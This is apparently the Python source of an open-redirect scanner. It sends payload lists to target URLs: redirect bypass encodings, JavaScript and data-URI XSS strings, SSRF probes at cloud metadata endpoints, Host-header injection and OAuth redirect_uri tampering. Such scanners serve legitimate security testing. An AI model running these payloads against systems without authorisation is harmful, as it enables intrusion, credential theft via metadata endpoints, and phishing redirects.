"""
Open Redirect Scanner v2.0

Detects:
1. Parameter-based redirects (url=, redirect=, next=, etc.)
2. Header injection redirects (Host, X-Forwarded-Host)
3. JavaScript-based redirects (window.location, document.location, location.replace/assign)
4. Meta refresh redirects
5. Protocol-relative redirects (//evil.com)
6. Data URI redirects
7. Encoding bypass (double, unicode, IP obfuscation, null byte)
8. Fragment-based redirects

Integrates with: main_v3 pipeline
"""

import re
import asyncio
import aiohttp
from typing import Dict, List, Optional
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qs, urlunparse, quote
from loguru import logger


@dataclass
class RedirectResult:
    url: str
    parameter: str
    vulnerable: bool = False
    redirect_type: str = ""       # param_redirect, meta_redirect, js_redirect, header_redirect
    payload_used: str = ""
    final_url: str = ""           # Where it actually redirects
    confidence: float = 0.0
    severity: str = "medium"


# Canary domain for redirect detection
_REDIR_DOMAIN = "redirect-test.madydork.invalid"

# Redirect payloads — use the canary domain instead of evil.com
# to enable precise detection without substring false-positives
REDIRECT_PAYLOADS = [
    # ── Direct external URL ──────────────────────
    (f"https://{_REDIR_DOMAIN}/", "direct"),
    (f"http://{_REDIR_DOMAIN}/", "direct"),

    # ── Protocol-relative ────────────────────────
    (f"//{_REDIR_DOMAIN}/", "protocol_relative"),

    # ── Backslash tricks ─────────────────────────
    (f"\\\\{_REDIR_DOMAIN}/", "backslash"),
    (f"/\\{_REDIR_DOMAIN}/", "backslash"),
    (f"\\/{_REDIR_DOMAIN}/", "backslash_rev"),

    # ── URL encoding bypass ──────────────────────
    (f"https:%2F%2F{_REDIR_DOMAIN}/", "encoded_slashes"),
    (f"//%2F{_REDIR_DOMAIN}/", "encoded_slash"),
    (f"%2F%2F{_REDIR_DOMAIN}/", "double_encoded_slashes"),

    # ── Null byte injection ──────────────────────
    (f"https://{_REDIR_DOMAIN}/%00/", "null_byte"),
    (f"/%00//{_REDIR_DOMAIN}/", "null_byte_proto"),

    # ── Tab/newline injection ────────────────────
    (f"https://{_REDIR_DOMAIN}/%09/", "whitespace_tab"),
    (f"https://{_REDIR_DOMAIN}/%0d%0a/", "crlf_redirect"),

    # ── Domain confusion ─────────────────────────
    (f"https://{_REDIR_DOMAIN}@target.com/", "at_sign"),
    (f"https://{_REDIR_DOMAIN}%23@target.com/", "at_sign_encoded"),

    # ── JavaScript redirect ──────────────────────
    ("javascript:alert(document.domain)//", "javascript"),
    ("javascript%3Aalert(document.domain)//", "javascript_encoded"),
    ("JaVaScRiPt:alert(document.domain)//", "javascript_case"),
    ("\x01javascript:alert(document.domain)", "javascript_ctrl"),

    # ── Data URI ─────────────────────────────────
    ("data:text/html,<script>alert(1)</script>", "data_uri"),
    ("data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "data_uri_b64"),

    # ── IP obfuscation for redirects ─────────────
    ("http://0x7f000001/", "ip_hex"),
    ("http://2130706433/", "ip_decimal"),
    ("http://0177.0.0.1/", "ip_octal"),
    ("http://[::1]/", "ip_ipv6_loopback"),
    ("http://①②⑦.⓪.⓪.①/", "ip_unicode"),

    # ── Fragment-based ───────────────────────────
    (f"#{_REDIR_DOMAIN}", "fragment"),
    (f"https://target.com#{_REDIR_DOMAIN}", "fragment_full"),
    # ── Double / triple URL encoding chains ───────
    (f"%252f%252f{_REDIR_DOMAIN}/", "double_encoded_slashes2"),
    (f"%25252f%25252f{_REDIR_DOMAIN}/", "triple_encoded_slashes"),
    (f"https%253A%252F%252F{_REDIR_DOMAIN}/", "double_encoded_full"),

    # ── URL parser differential payloads ─────────
    (f"https://{_REDIR_DOMAIN}%23@target.com/", "hash_at_confusion"),
    (f"https://target.com\\@{_REDIR_DOMAIN}/", "backslash_at_confusion"),
    (f"https://{_REDIR_DOMAIN}%00@target.com/", "null_at_confusion"),
    (f"https://target.com%252f%252f{_REDIR_DOMAIN}/", "double_slash_inject"),

    # ── SSRF-via-redirect chains (internal IPs) ────
    ("http://169.254.169.254/latest/meta-data/", "ssrf_aws_metadata"),
    ("http://metadata.google.internal/computeMetadata/v1/", "ssrf_gcp_metadata"),
    ("http://127.0.0.1:80/", "ssrf_localhost"),
    ("http://[::1]/", "ssrf_ipv6_localhost"),
    ("http://0.0.0.0/", "ssrf_all_interfaces"),

    # ── Relative path tricks ──────────────────
    (f"//{_REDIR_DOMAIN}/../path", "relative_path_bypass"),
    (f".{_REDIR_DOMAIN}", "dot_prefix_bypass"),]


class OpenRedirectScanner:
    """Open Redirect detection engine v2.0."""

    def __init__(self, config=None):
        self.timeout = 10
        self.max_params = 6
        self._semaphore = asyncio.Semaphore(8)
        self._max_body_read = 50_000

    async def scan(
        self, url: str, session: aiohttp.ClientSession, waf_name: Optional[str] = None,
    ) -> List[RedirectResult]:
        """Test URL parameters for open redirect vulnerabilities."""
        results: List[RedirectResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            # Even without query params, test header-based redirects
            hdr_results = await self._test_header_redirect(url, session)
            results.extend(hdr_results)
            return results

        param_names = self._prioritize_params(list(params.keys()))[:self.max_params]
        logger.debug(f"[REDIRECT] Testing {len(param_names)} params on {url[:60]}")

        for pname in param_names:
            for payload, ptype in REDIRECT_PAYLOADS:
                result = await self._test_redirect(url, pname, params, payload, ptype, session)
                if result:
                    results.append(result)
                    break  # Found vuln for this param, move on

        # Header-based redirect tests
        hdr_results = await self._test_header_redirect(url, session)
        results.extend(hdr_results)

        # OAuth redirect_uri parameter tests
        oauth_results = await self._test_oauth_redirect(url, session)
        results.extend(oauth_results)

        if results:
            logger.info(f"[REDIRECT] Found {len(results)} open redirects on {url[:60]}")

        return results

    def _prioritize_params(self, params: List[str]) -> List[str]:
        """Sort params by redirect likelihood."""
        HIGH = {
            'url', 'redirect', 'redir', 'next', 'return', 'returnurl', 'return_url',
            'dest', 'destination', 'continue', 'forward', 'go', 'goto', 'target',
            'out', 'link', 'to', 'uri', 'path', 'callback', 'fallback',
            'checkout_url', 'login_url', 'logout', 'image_url', 'redirect_uri',
            'redirect_url', 'success', 'error', 'data', 'reference', 'site',
            'return_to', 'next_url', 'rurl', 'r', 'u', 'q', 'ref', 'referer',
            'back', 'backurl', 'back_url', 'origin', 'origin_url', 'jump',
        }

        def score(p):
            return 0 if p.lower() in HIGH else 1

        return sorted(params, key=score)

    async def _test_redirect(
        self, url: str, param: str, params: Dict,
        payload: str, ptype: str, session: aiohttp.ClientSession,
    ) -> Optional[RedirectResult]:
        """Test a single redirect payload."""
        async with self._semaphore:
            try:
                # FIX: Use _inject_param_raw to avoid double-encoding %xx payloads
                test_url = self._inject_param_raw(url, param, params, payload)

                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=False,
                    max_redirects=0,
                ) as resp:
                    location = resp.headers.get("Location", "")
                    status = resp.status

                    # 3xx redirect to external domain
                    if status in (301, 302, 303, 307, 308) and location:
                        if self._is_external_redirect(url, location):
                            return RedirectResult(
                                url=url, parameter=param, vulnerable=True,
                                redirect_type=f"param_{ptype}",
                                payload_used=payload,
                                final_url=location,
                                confidence=0.95 if _REDIR_DOMAIN in location else 0.85,
                                severity="medium",
                            )

                    # Check for meta refresh or JS redirect in body
                    if status == 200:
                        body = await self._safe_read_body(resp)
                        body_result = self._check_body_redirect(
                            url, param, payload, ptype, body,
                        )
                        if body_result:
                            return body_result

            except Exception as e:
                logger.debug(f"[REDIRECT] Test error: {e}")
        return None

    async def _test_header_redirect(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[RedirectResult]:
        """Test header-based redirects (Host, X-Forwarded-Host)."""
        results: List[RedirectResult] = []

        header_payloads = [
            ({"Host": _REDIR_DOMAIN}, "host_header"),
            ({"X-Forwarded-Host": _REDIR_DOMAIN}, "x_forwarded_host"),
            ({"X-Forwarded-For": _REDIR_DOMAIN}, "x_forwarded_for"),
            ({"X-Original-URL": f"https://{_REDIR_DOMAIN}/"}, "x_original_url"),
        ]

        for inject_headers, htype in header_payloads:
            async with self._semaphore:
                try:
                    async with session.get(
                        url, headers=inject_headers, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        location = resp.headers.get("Location", "")
                        if resp.status in (301, 302, 303, 307, 308) and location:
                            if _REDIR_DOMAIN in location:
                                results.append(RedirectResult(
                                    url=url,
                                    parameter=f"[{htype}]",
                                    vulnerable=True,
                                    redirect_type="header_redirect",
                                    payload_used=str(inject_headers),
                                    final_url=location,
                                    confidence=0.90,
                                    severity="high",
                                ))
                                break
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

        return results

    def _check_body_redirect(
        self, url: str, param: str, payload: str, ptype: str, body: str,
    ) -> Optional[RedirectResult]:
        """Check response body for redirect patterns (meta refresh, JS)."""
        if not body:
            return None

        # Meta refresh
        meta_match = re.search(
            r'<meta[^>]+http-equiv=["\']?refresh["\']?[^>]+content=["\'].*?url=([^"\'>\s]+)',
            body, re.I,
        )
        if meta_match:
            redirect_url = meta_match.group(1)
            if self._is_external_redirect_str(url, redirect_url):
                return RedirectResult(
                    url=url, parameter=param, vulnerable=True,
                    redirect_type="meta_redirect",
                    payload_used=payload,
                    final_url=redirect_url,
                    confidence=0.85, severity="medium",
                )

        # JS redirect — comprehensive pattern
        # Matches: window.location = "...", location.href = "...",
        # location.assign("..."), location.replace("...")
        js_patterns = [
            r'(?:window\.location|document\.location|location\.href)\s*=\s*["\']([^"\']+)',
            r'(?:location\.(?:assign|replace))\s*\(\s*["\']([^"\']+)',
            r'window\.open\s*\(\s*["\']([^"\']+)',
            r'(?:window\.location|document\.location|location\.href)\s*=\s*(?:decodeURIComponent|unescape)\s*\(\s*["\']([^"\']+)',
        ]
        for pattern in js_patterns:
            js_match = re.search(pattern, body, re.I)
            if js_match:
                redirect_url = js_match.group(1)
                if self._is_external_redirect_str(url, redirect_url):
                    return RedirectResult(
                        url=url, parameter=param, vulnerable=True,
                        redirect_type="js_redirect",
                        payload_used=payload,
                        final_url=redirect_url,
                        confidence=0.80, severity="medium",
                    )

        return None

    def _is_external_redirect(self, original_url: str, location: str) -> bool:
        """Check if a Location header points to an external domain."""
        try:
            loc_parsed = urlparse(location)
            orig_parsed = urlparse(original_url)
            if not loc_parsed.netloc:
                return False
            orig_domain = orig_parsed.netloc.split(':')[0].lower()
            loc_domain = loc_parsed.netloc.split(':')[0].lower()
            # External = different domain (not same or subdomain)
            return loc_domain != orig_domain and not loc_domain.endswith(f".{orig_domain}")
        except Exception:
            return False

    def _is_external_redirect_str(self, original_url: str, redirect_url: str) -> bool:
        """Check if a redirect URL string points externally."""
        if _REDIR_DOMAIN in redirect_url:
            return True
        # Also catch protocol-relative
        if redirect_url.startswith("//"):
            redirect_url = "https:" + redirect_url
        return self._is_external_redirect(original_url, redirect_url)

    def _inject_param_raw(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with injected parameter — does NOT re-encode the payload value."""
        parsed = urlparse(url)
        parts = []
        for k, v in params.items():
            if k == param:
                # Payload is already encoded as needed — pass through raw
                parts.append(f"{quote(k, safe='')}={value}")
            else:
                val = v[0] if isinstance(v, list) else v
                parts.append(f"{quote(k, safe='')}={quote(str(val), safe='')}")
        new_query = '&'.join(parts)
        return urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment,
        ))

    async def _safe_read_body(self, resp: aiohttp.ClientResponse) -> str:
        """Read body with size limit."""
        try:
            raw = await resp.content.read(self._max_body_read)
            return raw.decode("utf-8", errors="replace")
        except Exception:
            return ""

    # ── OAuth redirect_uri manipulation ───────────────────

    async def _test_oauth_redirect(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[RedirectResult]:
        """Test for open redirect in OAuth-style redirect_uri parameters.

        Probes common OAuth endpoints with manipulated redirect_uri values
        including path traversal, fragment injection, and scheme changes.
        """
        results: List[RedirectResult] = []
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        oauth_paths = [
            "/oauth/authorize", "/authorize", "/auth", "/login",
            "/oauth2/authorize", "/connect/authorize",
            "/api/oauth/authorize", "/oauth/callback",
        ]

        redirect_uri_payloads = [
            f"https://{_REDIR_DOMAIN}/callback",
            f"{base}/callback/../../../{_REDIR_DOMAIN}",
            f"{base}@{_REDIR_DOMAIN}/callback",
            f"{base}/callback#{_REDIR_DOMAIN}",
            f"{base}/callback%23@{_REDIR_DOMAIN}",
            f"http://{parsed.netloc}/callback",  # scheme downgrade
        ]

        for path in oauth_paths:
            test_base = f"{base}{path}"
            for redir_payload in redirect_uri_payloads:
                async with self._semaphore:
                    try:
                        test_url = f"{test_base}?redirect_uri={quote(redir_payload, safe='')}&response_type=code&client_id=test"
                        async with session.get(
                            test_url, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                            allow_redirects=False,
                        ) as resp:
                            if resp.status in (301, 302, 303, 307, 308):
                                location = resp.headers.get("Location", "")
                                if _REDIR_DOMAIN in location or self._is_external_redirect(url, location):
                                    results.append(RedirectResult(
                                        url=test_url,
                                        parameter="redirect_uri",
                                        vulnerable=True,
                                        redirect_type="oauth_redirect_uri",
                                        payload_used=redir_payload,
                                        final_url=location,
                                        confidence=0.90,
                                        severity="high",
                                    ))
                                    return results  # One OAuth redirect is enough
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        continue

        return results

